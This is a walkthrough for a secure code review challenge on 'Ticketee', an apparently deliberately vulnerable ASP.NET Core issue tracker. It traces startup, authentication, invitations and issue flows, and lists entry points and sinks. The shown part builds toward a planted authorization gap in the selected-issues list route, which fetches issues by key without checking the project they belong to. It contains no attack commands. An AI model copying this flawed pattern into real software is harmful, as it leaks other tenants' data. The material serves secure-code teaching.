# Secure Code Review — Challenge #10: Ticketee — Solution

<table>
<tr>
<td width="100%">

<a href="https://youtu.be/MnlLiM31unc">
  <img src="https://img.youtube.com/vi/MnlLiM31unc/hqdefault.jpg" align="right" width="240" alt="Watch the walkthrough">
</a>

### 🎥 This solution is explained in detail on my YouTube Channel <img src="../../assets/AppSec_Untangled_Logo.jpg" width="30"> [AppSec Untangled](https://www.youtube.com/@AppSecUntangled)

Full walkthrough of the review process, the finding, and the fix.

[![Watch on YouTube](https://img.shields.io/badge/▶_Watch_the_walkthrough-FF0000?style=for-the-badge&logo=youtube&logoColor=white)](https://youtu.be/MnlLiM31unc)

</td>
</tr>
</table>

---

# Part I: Review Steps

*The methodology followed to build a mental model of the system before looking for the flaw. It
mirrors the [suggested methodology](../../README.md#suggested-methodology): scope → entry points →
sinks → threat model → mitigation review.*

## 1. 🗺️ Application scope & architecture

**Ticketee** is a small Jira-style issue tracker. In one glance:

- **What it is:** teams register, create **projects**, invite teammates, and track **issues** on a
  board. Issues have human-friendly keys like `APOL-001` and Markdown descriptions.
- **Stack:** **[ASP.NET Core](https://learn.microsoft.com/en-us/aspnet/core/introduction-to-aspnet-core)
  on .NET 10**, written in C#.
- **Two front doors, one server:** a JSON API under `/api` (**API controllers**) and a server-rendered
  HTML UI (**[Razor Pages](https://learn.microsoft.com/en-us/aspnet/core/razor-pages/)**).
- **Data store:** **PostgreSQL** via **[Entity Framework Core](https://learn.microsoft.com/en-us/ef/core/)**
  (EF Core, Microsoft's ORM) and the [Npgsql provider](https://www.npgsql.org/efcore/).
- **Authentication:** **[ASP.NET Core Identity](https://learn.microsoft.com/en-us/aspnet/core/security/authentication/identity)**,
  with a session cookie for the UI and a bearer token for the API.
- **Authorization:** by **project membership**. The project lead (creator) and accepted members can
  see a project; only the lead can invite.
- **Packaging:** everything runs under Docker Compose.

Let's follow the system as four stories: how the app starts, then three user journeys.

### 🚀 What happens when the app starts

![What happens when the app starts](diagrams/01-startup.png)

<sub>Diagram source: [Mermaid](diagrams/01-startup.mmd) · [Excalidraw](diagrams/01-startup.excalidraw)</sub>

> **New to ASP.NET Core?** The big difference from Spring (Challenge #9): **there is no annotation
> scanning for your own classes.** Everything the app uses is registered *explicitly*, by name, in one
> file — `Program.cs`. To find out how requests are authenticated or which classes exist as
> services, you read `Program.cs` top to bottom: first the `builder.Services.Add…` calls (what
> exists), then the `app.Use…` calls (what runs on **every** request, in order). The two
> conventions that *are* discovered automatically are **controllers** (classes deriving from
> `ControllerBase`) and **Razor Pages** (`.cshtml` files under `Pages/` with an `@page` line).

1. **Start the app with Docker Compose** — `docker-compose up --build` starts two containers: our `app` and a stock
   `postgres:16`. Only the app is ours; Postgres is a black box on the `app-network` bridge, and its
   port is not published to the host. The app gets its database connection string from an
   environment variable named `ConnectionStrings__Default`, and its encryption keys live in the
   `app_keys` volume
   ([docker-compose.yml#L19-L34](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/docker-compose.yml#L19-L34)):

   ```yaml
   app:
     build: .
     environment:
       ConnectionStrings__Default: Host=db;Port=5432;Database=ticketee;Username=ticketee;Password=${POSTGRES_PASSWORD}
     volumes:
       - app_keys:/app/keys
   ```

2. **Build the image: compile the C# code into one program** — the Dockerfile is a two-stage build. The SDK image runs
   [`dotnet publish`](https://learn.microsoft.com/en-us/dotnet/core/tools/dotnet-publish), which
   restores the NuGet packages listed in
   [Ticketee.csproj](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Ticketee.csproj#L11-L16)
   (HtmlSanitizer, Markdig, Identity + EF Core, Npgsql), compiles the C# code **and the Razor
   views**, and writes `Ticketee.dll` to `/app`. The runtime image (`aspnet:10.0`, no compiler) copies
   it in and runs as the image's built-in non-root user `app`
   ([rootless .NET images](https://devblogs.microsoft.com/dotnet/securing-containers-with-rootless/))
   ([Dockerfile#L1-L29](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Dockerfile#L1-L29)):

   ```dockerfile
   FROM mcr.microsoft.com/dotnet/sdk:10.0 AS build
   RUN dotnet publish Ticketee.csproj -c Release -o /app --no-restore

   FROM mcr.microsoft.com/dotnet/aspnet:10.0
   ENV ASPNETCORE_HTTP_PORTS=3000 ASPNETCORE_ENVIRONMENT=Production DATA_PROTECTION_KEYS_PATH=/app/keys
   USER app
   ENTRYPOINT ["dotnet", "Ticketee.dll"]
   ```

3. **Run the program, which starts at the top of Program.cs** — the image's `ENTRYPOINT dotnet Ticketee.dll` starts the program's entry
   point. There is no `class Program { static void Main() }` to search for: modern C# uses
   [top-level statements](https://learn.microsoft.com/en-us/dotnet/csharp/fundamentals/program-structure/top-level-statements),
   so the code at the top of **`Program.cs` *is* `Main`**. This is where a reviewer starts reading
   ([Program.cs#L9-L12](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Program.cs#L9-L12)):

   ```csharp
   var builder = WebApplication.CreateBuilder(args);

   var connectionString = builder.Configuration.GetConnectionString("Default")
       ?? throw new InvalidOperationException("ConnectionStrings__Default is not configured");
   ```

4. **Load settings from appsettings.json and environment variables** —
   [`WebApplication.CreateBuilder`](https://learn.microsoft.com/en-us/aspnet/core/fundamentals/minimal-apis/webapplication)
   sets up the web server ([Kestrel](https://learn.microsoft.com/en-us/aspnet/core/fundamentals/servers/kestrel/endpoints),
   which listens on the port in `ASPNETCORE_HTTP_PORTS`), logging, and
   [configuration](https://learn.microsoft.com/en-us/aspnet/core/fundamentals/configuration/). Configuration
   is merged from `appsettings.json` and then **environment variables**, where a double underscore
   means "nested key": `ConnectionStrings__Default` becomes `ConnectionStrings:Default`, which is what
   `GetConnectionString("Default")` reads
   ([env var naming](https://learn.microsoft.com/en-us/aspnet/core/fundamentals/configuration/#environment-variables)).

5. **Register the building blocks: database, stores, services** — the `builder.Services.Add…` calls fill ASP.NET Core's built-in
   [dependency injection (DI) container](https://learn.microsoft.com/en-us/aspnet/core/fundamentals/dependency-injection).
   Each `Add…` line registers a class and its
   [lifetime](https://learn.microsoft.com/en-us/aspnet/core/fundamentals/dependency-injection#service-lifetimes):
   **scoped** means "one instance per HTTP request", **singleton** means "one for the whole app".
   This list *is* the app's architecture: a DbContext, three **stores** (database access), three
   **services** (business rules), and a Markdown renderer
   ([Program.cs#L14-L22](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Program.cs#L14-L22)):

   ```csharp
   builder.Services.AddDbContext<TicketeeDbContext>(o => o.UseNpgsql(connectionString));

   builder.Services.AddSingleton<MarkdownRenderer>();
   builder.Services.AddScoped<ProjectStore>();
   builder.Services.AddScoped<InvitationStore>();
   builder.Services.AddScoped<IssueStore>();
   builder.Services.AddScoped<AuthService>();
   builder.Services.AddScoped<ProjectService>();
   builder.Services.AddScoped<IssueService>();
   ```

   Nobody calls `new IssueService(...)`. When a controller asks for an `IssueService` in its
   constructor, the container builds one and fills in *its* constructor parameters too
   ([constructor injection](https://learn.microsoft.com/en-us/aspnet/core/fundamentals/dependency-injection#overview-of-dependency-injection)).
   That is how the layers get connected: **controller/page → service → store → DbContext**
   ([Services.cs#L210-L221](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/Services.cs#L210-L221)):

   ```csharp
   public class IssueService
   {
       private readonly IssueStore _issues;
       private readonly ProjectService _projects;

       public IssueService(IssueStore issues, ProjectService projects)   // filled in by the DI container
   ```

6. **Set up encryption keys, user accounts and login methods** — first, `AddDataProtection` configures
   [Data Protection](https://learn.microsoft.com/en-us/aspnet/core/security/data-protection/introduction),
   ASP.NET's built-in encryption for cookies, tokens and antiforgery values. Its keys are kept in
   `/app/keys` (the Docker volume), so sessions survive a restart
   ([Program.cs#L24-L29](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Program.cs#L24-L29)).
   Then `AddTicketeeAuth` (an extension method in `Auth/Auth.cs`) registers Identity's user store,
   password rules and lockout, and **three authentication schemes**
   ([Auth.cs#L18-L67](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Auth/Auth.cs#L18-L67)):

   ```csharp
   .AddPolicyScheme(DefaultScheme, "Cookie for pages, bearer token for the API", o =>
       o.ForwardDefaultSelector = context => IsApiRequest(context.Request)
           ? IdentityConstants.BearerScheme
           : IdentityConstants.ApplicationScheme)
   .AddBearerToken(IdentityConstants.BearerScheme, o => o.BearerTokenExpiration = TimeSpan.FromHours(1))
   .AddIdentityCookies();
   ```

   - The **default** scheme is a [policy scheme](https://learn.microsoft.com/en-us/aspnet/core/security/authentication/policyschemes):
     it doesn't authenticate anything itself, it *forwards* to another scheme. Paths under `/api`
     go to the bearer scheme, everything else to the cookie scheme.
   - The **bearer token** scheme is ASP.NET's own
     [opaque token](https://learn.microsoft.com/en-us/aspnet/core/security/authentication/identity-api-authorization)
     (encrypted with Data Protection — not a JWT).
   - The **Identity cookie** is a [cookie authentication](https://learn.microsoft.com/en-us/aspnet/core/security/authentication/cookie)
     scheme named `ticketee_session`, `HttpOnly`, `SameSite=Lax`.

7. **Register rate limiting, the API, the web pages and CSRF protection** — `AddRateLimiter`,
   `AddControllers`, `AddRazorPages` and `AddAntiforgery` are the rest of the registrations
   ([Program.cs#L32-L52](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Program.cs#L32-L52)):

   ```csharp
   builder.Services.AddControllers();
   builder.Services.AddRazorPages(o =>
   {
       o.Conventions.AuthorizeFolder("/Projects");
       o.Conventions.AuthorizePage("/Invitations");
   });
   ```

   - `AddControllers()` makes the framework **discover every controller class** in the assembly
     (here, all in [Api/ApiControllers.cs](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Api/ApiControllers.cs)).
     Each one's URL comes from its
     [`[Route]` attribute](https://learn.microsoft.com/en-us/aspnet/core/mvc/controllers/routing#attribute-routing-for-rest-apis),
     e.g. `[Route("api/projects/{key}/issues")]`.
   - `AddRazorPages()` discovers every `.cshtml` under `Pages/`. A page's URL comes from its `@page`
     line (e.g. `@page "/projects/{key}/issues"`), and its C# logic lives in the matching
     `.cshtml.cs` **PageModel** class, whose `OnGet`/`OnPost` methods run for GET/POST.
   - `AuthorizeFolder("/Projects")` is a
     [Razor Pages authorization convention](https://learn.microsoft.com/en-us/aspnet/core/security/authorization/razor-pages-authorization):
     every page in that folder requires a logged-in user.

8. **Create the database tables if they are missing** — `builder.Build()` freezes the registrations. The app then opens a
   DI scope, asks for the `TicketeeDbContext` and calls
   [`EnsureCreated`](https://learn.microsoft.com/en-us/ef/core/managing-schemas/ensure-created), which
   creates the tables from the C# model if they don't exist yet (retrying while Postgres starts)
   ([Program.cs#L54-L73](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Program.cs#L54-L73)).
   The model is defined by the entity classes in
   [Data/Entities.cs](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Data/Entities.cs)
   and configured in
   [TicketeeDbContext.cs](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Data/TicketeeDbContext.cs),
   which inherits Identity's tables (`AspNetUsers`, …) and adds `projects`, `project_members`,
   `invitations` and `issues`.

9. **Line up the checks every request passes through** — the `app.Use…` calls build the middleware pipeline, and this is the most important part for a security review.
   Each `app.Use…` adds a [middleware](https://learn.microsoft.com/en-us/aspnet/core/fundamentals/middleware/):
   a step that **every request passes through, in the order written**, before it reaches a controller
   or page (and that the response passes back through in reverse). The
   [order matters](https://learn.microsoft.com/en-us/aspnet/core/fundamentals/middleware/#middleware-order):
   authentication must run before authorization, for example
   ([Program.cs#L75-L109](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Program.cs#L75-L109)):

   ```csharp
   app.UseExceptionHandler(...);            // 1. turn crashes into a generic 500 (no stack traces)
   app.Use(... security headers ...);       // 2. CSP, nosniff, X-Frame-Options, Referrer-Policy
   app.UseWhen(not /api, UseStatusCodePagesWithReExecute("/status/{0}"));   // 3. friendly 403/404 pages
   app.UseStaticFiles();                    // 4. serve wwwroot/ (css, js, logo)
   app.UseRouting();                        // 5. pick the endpoint (controller action or page) for the URL
   app.UseRateLimiter();                    // 6. throttle login/register POSTs
   app.UseAuthentication();                 // 7. read the cookie or bearer token → HttpContext.User
   app.UseApiSecurityStampValidation();     // 8. reject API tokens whose security stamp changed (logout)
   app.UseAuthorization();                  // 9. enforce [Authorize] / AuthorizeFolder
   app.MapControllers();                    // 10. run the controller action
   app.MapRazorPages();                     //     or the Razor Page
   ```

   ![What every request passes through](diagrams/02-request-pipeline.png)

   <sub>Diagram source: [Mermaid](diagrams/02-request-pipeline.mmd) · [Excalidraw](diagrams/02-request-pipeline.excalidraw)</sub>

10. **Start listening for requests on port 3000** — `app.Run()` starts Kestrel, and the app serves both the UI and the API.

From here on every feature follows the same layering, so it's worth naming once:

- **Controllers** ([Api/ApiControllers.cs](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Api/ApiControllers.cs))
  and **PageModels** (`Pages/**/*.cshtml.cs`) parse the request and call a service. They share the
  same services, so the UI and the API apply the same rules.
- **Services** ([Services/Services.cs](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/Services.cs))
  hold the business and authorization rules and throw an `AppException(status, message)` on
  failure. For the API, the
  [exception filter](https://learn.microsoft.com/en-us/aspnet/core/mvc/controllers/filters#exception-filters)
  `ApiExceptionFilter` turns it into `{"error": …}` with that status
  ([ApiControllers.cs#L40-L57](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Api/ApiControllers.cs#L40-L57)).
- **Stores** ([Stores/Stores.cs](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Stores/Stores.cs))
  are the only code that queries the database. They use **LINQ**: C# expressions like
  `.Where(p => p.Key == key)` that EF Core
  [translates into parameterized SQL](https://learn.microsoft.com/en-us/ef/core/querying/how-query-works)
  when the query runs. For example, `ProjectStore.FindByKeyAsync` becomes
  `SELECT … FROM projects AS p … WHERE p."Key" = $1 LIMIT 1` (captured from the Postgres log).

### 🔄 What happens for the main stories

Three stories cover the app's real work:

1. **Register & log in** (and log out)
2. **Create a project, invite a teammate, accept**
3. **Work with issues** (create, view, board, issue list)

#### Story 1: Register & log in

![Register, log in and log out](diagrams/03-auth.png)

<sub>Diagram source: [Mermaid](diagrams/03-auth.mmd) · [Excalidraw](diagrams/03-auth.excalidraw)</sub>

1. **Sign up with email, password and name** — `POST /register` (the UI form) and its JSON twin
   `POST /api/auth/register` hand the details to `AuthService`
   ([Register.cshtml.cs](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Pages/Register.cshtml.cs),
   [ApiControllers.cs#L72-L82](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Api/ApiControllers.cs#L72-L82)).

2. **Check the details are valid and the email is free** — `AuthService.RegisterAsync` trims and lower-cases the email, checks lengths and
   required fields, and maps Identity's duplicate-email error to `409`
   ([Services.cs#L40-L64](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/Services.cs#L40-L64)).

3. **Save the account with a hashed password** — Identity's
   [`UserManager.CreateAsync`](https://learn.microsoft.com/en-us/aspnet/core/security/authentication/identity#register)
   checks the password rules (8+ characters here), hashes the password with
   [`PasswordHasher`](https://learn.microsoft.com/en-us/dotnet/api/microsoft.aspnetcore.identity.passwordhasher-1)
   (salted PBKDF2) and inserts the row into `AspNetUsers`. The plain password is never stored.

4. **Log in with email and password** — the login form posts to `POST /login` (or the API to
   `POST /api/auth/login`).

5. **Look up the account by email** — `AuthService.ValidateCredentialsAsync` looks the user up. An unknown email
   still pays for one hash check, so response timing doesn't reveal which emails exist
   ([Services.cs#L66-L86](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/Services.cs#L66-L86)):

   ```csharp
   var user = await _users.FindByEmailAsync(email);
   if (user is null)
   {
       Hasher.VerifyHashedPassword(new User(), DummyHash, password);
       throw AppException.Unauthorized("Invalid credentials");
   }

   var result = await _signIn.CheckPasswordSignInAsync(user, password, lockoutOnFailure: true);
   ```

6. **Check the password, lock the account after 5 failures** —
   [`SignInManager.CheckPasswordSignInAsync`](https://learn.microsoft.com/en-us/dotnet/api/microsoft.aspnetcore.identity.signinmanager-1.checkpasswordsigninasync)
   verifies the hash and, because `lockoutOnFailure` is `true`, counts failures in the user's row:
   after 5 the account is locked for 15 minutes
   ([lockout options](https://learn.microsoft.com/en-us/aspnet/core/security/authentication/identity-configuration#lockout),
   [Auth.cs#L29-L31](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Auth/Auth.cs#L29-L31)).

7. **Return a session cookie (web) or a token (API)** — on success the app builds a
   [`ClaimsPrincipal`](https://learn.microsoft.com/en-us/aspnet/core/security/authentication/#authentication-concepts)
   holding the user id, email, display name and the user's **security stamp**, and encrypts it with
   Data Protection:
   - **Web UI:** `SignInAsync(user)` sets it as the `ticketee_session` cookie (`HttpOnly`,
     `SameSite=Lax`), then the page redirects to `ReturnUrl` only if it is a local URL
     ([Login.cshtml.cs#L21-L34](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Pages/Login.cshtml.cs#L21-L34)).
   - **API:** `ApiTokenIssuer` protects the same principal with the bearer scheme's key and login
     returns it as `token`
     ([Auth.cs#L100-L125](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Auth/Auth.cs#L100-L125),
     [ApiControllers.cs#L84-L94](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Api/ApiControllers.cs#L84-L94)).

   On every later request, `UseAuthentication` decrypts the cookie (pages) or the
   `Authorization: Bearer` header (`/api`) back into `HttpContext.User`, and controllers read the user
   id from it with `User.GetUserId()`.

8. **Log out** — the Log out button posts to `POST /logout` (or the API to `POST /api/auth/logout`) to ask to end the session
   ([Logout.cshtml.cs#L22-L27](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Pages/Logout.cshtml.cs#L22-L27),
   [ApiControllers.cs#L96-L103](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Api/ApiControllers.cs#L96-L103)).

9. **Change the security stamp, ending every session** —
   [`UserManager.UpdateSecurityStampAsync`](https://learn.microsoft.com/en-us/dotnet/api/microsoft.aspnetcore.identity.usermanager-1.updatesecuritystampasync)
   writes a new security stamp to the user's row. Because the app sets
   [`SecurityStampValidatorOptions.ValidationInterval`](https://learn.microsoft.com/en-us/dotnet/api/microsoft.aspnetcore.identity.securitystampvalidatoroptions)
   to zero, every cookie request compares the stamp inside the cookie with the database and rejects
   it if they differ; for bearer tokens, `UseApiSecurityStampValidation` does the same check
   ([Auth.cs#L65](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Auth/Auth.cs#L65),
   [Auth.cs#L70-L84](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Auth/Auth.cs#L70-L84)).
   So logging out ends **all** of that user's sessions immediately.

#### Story 2: Create a project, invite a teammate, accept

![Create a project, invite a teammate, accept](diagrams/04-invite.png)

<sub>Diagram source: [Mermaid](diagrams/04-invite.mmd) · [Excalidraw](diagrams/04-invite.excalidraw)</sub>

1. **Create a project** — `POST /api/projects {name}`: any logged-in user can create a project, from the API or the
   "New project" form
   ([ApiControllers.cs#L119-L124](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Api/ApiControllers.cs#L119-L124)).

2. **Make a short key from the name (Apollo Mission becomes APOL)** — `ProjectService.CreateAsync` validates the name and
   derives the project key from its first four letters, upper-cased and padded with `X`
   ([Services.cs#L115-L132](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/Services.cs#L115-L132)):

   ```csharp
   public static string DeriveKey(string name)
   {
       var letters = new string(name.Where(char.IsAsciiLetter).ToArray()).ToUpperInvariant();
       return (letters.Length > 4 ? letters[..4] : letters).PadRight(4, 'X');
   }
   ```

3. **Save the project with the creator as lead and member** — `ProjectStore.CreateAsync` inserts the project with the creator as its
   **lead** and a `project_members` row for them. If the key is taken, it tries `APOL2`, `APOL3`, …
   ([Stores.cs#L47-L72](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Stores/Stores.cs#L47-L72)).

4. **Invite a teammate by email** — `POST /api/projects/{key}/invitations {email}`: the lead invites a teammate by email, from the
   API or the Members page
   ([ApiControllers.cs#L148-L159](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Api/ApiControllers.cs#L148-L159)).

5. **Check the caller is the project lead** — in `ProjectService.InviteAsync`, only the lead may invite; anyone else gets `403`
   ([Services.cs#L154-L166](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/Services.cs#L154-L166)):

   ```csharp
   if (project.LeadId != userId) throw AppException.Forbidden("Only the project lead can send invitations");

   var code = Convert.ToHexString(RandomNumberGenerator.GetBytes(16)).ToLowerInvariant();
   ```

6. **Save the invitation with a random code** — the code is 16 bytes from a CSPRNG
   ([`RandomNumberGenerator`](https://learn.microsoft.com/en-us/dotnet/api/system.security.cryptography.randomnumbergenerator)),
   returned only to the lead, who shares it with the teammate.

7. **Join with the invitation code** — `POST /api/projects/invitations/accept {code}`: the teammate pastes the code on the
   **Join a project** page (or calls the API)
   ([ApiControllers.cs#L161-L167](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Api/ApiControllers.cs#L161-L167)).

8. **Check the code is unused and was sent to this email** — in `ProjectService.AcceptInvitationAsync`, the code must exist, not have been used, and
   have been issued to the caller's email
   ([Services.cs#L174-L189](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/Services.cs#L174-L189)).

9. **Use up the code and add the member** — `InvitationStore.AcceptAsync`: acceptance is a conditional
   [`ExecuteUpdate`](https://learn.microsoft.com/en-us/ef/core/saving/execute-insert-update-delete)
   (`… WHERE AcceptedAt IS NULL`) inside a transaction, so a code can't be used twice, then the
   member row is added
   ([Stores.cs#L97-L119](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Stores/Stores.cs#L97-L119)).

#### Story 3: Work with issues

![Create, view and list issues](diagrams/05-issues.png)

<sub>Diagram source: [Mermaid](diagrams/05-issues.mmd) · [Excalidraw](diagrams/05-issues.excalidraw)</sub>

1. **Create an issue** — `POST /api/projects/{key}/issues {title, body}`: a member creates an issue from the API or the
   "Create issue" page
   ([ApiControllers.cs#L200-L207](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Api/ApiControllers.cs#L200-L207)).

2. **Check the caller is a member of the project in the URL** — **every** project-scoped request
   goes through `ProjectService.RequireAccessAsync`, which loads the project
   by key, then checks that the caller is its lead or a member
   ([Services.cs#L139-L147](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/Services.cs#L139-L147),
   [Stores.cs#L28-L30](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Stores/Stores.cs#L28-L30)).
   On the UI side, every project page derives from `ProjectPageModel`, whose `LoadProjectAsync`
   calls the same method
   ([PageSupport.cs#L19-L35](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Pages/PageSupport.cs#L19-L35)):

   ```csharp
   public async Task<Project> RequireAccessAsync(string key, int userId)
   {
       var project = await _projects.FindByKeyAsync(key);
       if (project is null) throw AppException.NotFound("Project not found");

       if (!await _projects.HasAccessAsync(userId, project.Id)) throw AppException.Forbidden();

       return project;
   }
   ```

3. **Save it with the next key (APOL-001, APOL-002, ...)** — in `IssueStore.CreateAsync`, the issue key is the project key plus a
   per-project sequence number (`APOL-001`, `APOL-002`, …). Type, priority and status come from
   allow-lists, and the assignee must be a project member
   ([Stores.cs#L145-L157](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Stores/Stores.cs#L145-L157)).

4. **Open one issue** — `GET /api/projects/{key}/issues/{issueKey}`. The issue page, the edit page,
   the board's drag-and-drop move and `PATCH` take the same path
   ([ApiControllers.cs#L192-L198](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Api/ApiControllers.cs#L192-L198)).

5. **Check the issue belongs to that project** — after `RequireAccessAsync`, `IssueService.GetAsync`
   loads the issue by key **and checks it against the project in the URL**
   ([Services.cs#L244-L250](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/Services.cs#L244-L250)):

   ```csharp
   var issue = await _issues.FindByKeyAsync(issueKey.ToUpperInvariant());
   if (issue is null || issue.ProjectId != project.Id)
       throw AppException.NotFound("Issue not found");
   ```

6. **Turn the Markdown description into safe HTML** — `MarkdownRenderer.Render`: on the issue page (and in previews), the description is
   rendered from Markdown and inserted as HTML
   ([MarkdownRenderer.cs#L41-L46](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/MarkdownRenderer.cs#L41-L46)).

7. **List issues, optionally only the selected ones** — `GET /api/projects/{key}/issues?status=…&issueKeys=…`,
   also the **Issues** tab.
   You can filter by status, or tick a few issues and click **Open selected**, which reloads the page
   with `?issueKeys=APOL-001&issueKeys=APOL-004` and shows those issues with their full descriptions
   — "share the link with your team"
   ([ApiControllers.cs#L183-L190](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Api/ApiControllers.cs#L183-L190),
   [Issues.cshtml.cs#L18-L32](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Pages/Projects/Issues.cshtml.cs#L18-L32)):

   ```csharp
   var project = await _projects.RequireAccessAsync(key, UserId);
   var issueKeys = IssueService.ParseKeys(Request.Query["issueKeys"]);
   var issues = await _issues.ListAsync(project, status, issueKeys);
   ```

8. **Load the project's issues, or the selected issues by key** — `IssueService.ListAsync` has two
   branches: without `issueKeys` it calls `ListByProjectAsync(project.Id, status)`, with `issueKeys` it
   calls `FindByKeysAsync(issueKeys)`
   ([Services.cs#L231-L242](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Services/Services.cs#L231-L242)).

9. **Show the issues with their descriptions** — the API returns `IssueDto`s; the page
   renders each selected issue's description through `MarkdownRenderer`.

Note the asymmetry: the single-issue routes check *both* the project in the URL and that the issue
belongs to it. The list route checks the project in the URL, then has two branches that load issues
in two different ways. Hold that thought for §4/5.

## 2. 🚪 Entry points

Pages require the `ticketee_session` cookie (`AuthorizeFolder("/Projects")`,
`AuthorizePage("/Invitations")`); `/api` controllers marked `[Authorize]` require a bearer token.
Untrusted input enters at:

- `POST /api/auth/register`, `POST /register` — *auth:* public, rate-limited — email, password, name.
- `POST /api/auth/login`, `POST /login` — *auth:* public, rate-limited + lockout — email, password,
  `ReturnUrl` (UI).
- `POST /api/auth/logout`, `POST /logout` — *auth:* token / cookie — none.
- `POST /api/projects`, `POST /projects` — *auth:* any user — project name, description.
- `GET /api/projects`, `GET /api/projects/{key}`, `GET /api/projects/{key}/members`,
  `GET /projects/{key}/members` — *auth:* project member — project `key`.
- `POST /api/projects/{key}/invitations`, `POST /projects/{key}/members` — *auth:* project lead —
  `key`, invitee email.
- `POST /api/projects/invitations/accept`, `POST /invitations` — *auth:* invited user — invitation
  code.
- `GET /api/projects/{key}/issues`, `GET /projects/{key}/issues`, `GET /projects/{key}` — *auth:*
  project member — `key`, `status`, **`issueKeys`** (repeated and/or comma-separated, up to 100).
- `GET /api/projects/{key}/issues/{issueKey}`, `GET /projects/{key}/issues/{issueKey}[/edit]` —
  *auth:* project member — `key`, `issueKey`.
- `POST /api/projects/{key}/issues`, `POST /projects/{key}/issues/new` (+ `?handler=Preview`) —
  *auth:* project member — title, Markdown body, type, priority, assignee.
- `PATCH /api/projects/{key}/issues/{issueKey}`, `POST /projects/{key}/issues/{issueKey}[/edit]`,
  `POST /projects/{key}?handler=Move` — *auth:* project member — `issueKey`, title, body, type,
  priority, status, assignee.
- `GET /health`, `GET /status/{code}` — *auth:* public — status code.

## 3. 🎯 Dangerous sinks (code & dependencies)

- **S1 — SQL built by EF Core from request values** → **SQL injection**. Every store query takes
  values from the path, query string or body (`key`, `issueKey`, `status`, `issueKeys`, email,
  invitation code)
  ([Stores.cs](https://github.com/mohamed-osama-aboelkheir/the-secure-code-review-challenge/blob/main/challenges/010-ticketee/Stores/Stores.cs)).

